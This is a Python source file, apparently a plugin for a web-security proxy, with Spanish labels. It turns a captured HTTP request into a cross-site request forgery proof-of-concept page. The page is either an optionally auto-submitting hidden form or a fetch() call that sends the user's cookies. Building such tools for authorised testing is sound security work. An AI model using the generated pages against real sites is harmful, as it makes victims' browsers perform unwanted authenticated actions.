from html import escape
from json import dumps
from urllib.parse import parse_qsl

FIELDS = [
    {"name": "auto", "label": "Enviar al abrir la página", "type": "checkbox",
     "default": False},
]
ACTIONS = [{"id": "poc", "label": "Generar PoC de CSRF"}]

FORM = """<!doctype html>
<html>
  <body>
    <form action="{url}" method="{method}"{enctype}>
{inputs}
      <button>Enviar</button>
    </form>{auto}
  </body>
</html>
"""
FETCH = """<!doctype html>
<html>
  <body>
    <button onclick="send()">Enviar</button>
    <script>
      function send() {{
        fetch({url}, {{
          method: {method},
          mode: "no-cors",
          credentials: "include",
          headers: {{"Content-Type": "text/plain"}},
          body: {body},
        }});
      }}{auto}
    </script>
  </body>
</html>
"""


def js(value):
    """Cadena de JavaScript que no puede cerrar la etiqueta <script>."""
    return dumps(value).replace("<", "\\u003c")


def content_type(request):
    for name, value in request["headers"].items():
        if name.lower() == "content-type":
            return (value[0] if isinstance(value, list) else value).lower()
    return ""


def on_action(action, request, cfg):
    method, body, kind = request["method"].upper(), request["body"], content_type(request)
    if method in ("GET", "POST") and (not body or "x-www-form-urlencoded" in kind):
        url, pairs = request["url"], parse_qsl(body, keep_blank_values=True)
        if method == "GET" and "?" in url:  # el formulario reemplaza la query
            url, query = url.split("?", 1)
            pairs = parse_qsl(query.split("#")[0], keep_blank_values=True)
        inputs = "\n".join(
            f'      <input type="hidden" name="{escape(k)}" value="{escape(v)}">'
            for k, v in pairs)
        auto = "\n    <script>document.forms[0].submit()</script>" if cfg["auto"] else ""
        return FORM.format(url=escape(url), method=method, enctype="", inputs=inputs,
                           auto=auto)
    note = ("<!-- El navegador lo envía como text/plain: funciona si el servidor no exige "
            f"{escape(kind or 'su Content-Type')}. -->\n")
    if method not in ("GET", "POST", "HEAD"):
        note = (f"<!-- {escape(method)} exige un preflight CORS: solo funciona si el "
                "servidor lo permite. -->\n")
    auto = "\n      send();" if cfg["auto"] else ""
    return note + FETCH.format(url=js(request["url"]), method=js(method), body=js(body),
                               auto=auto)
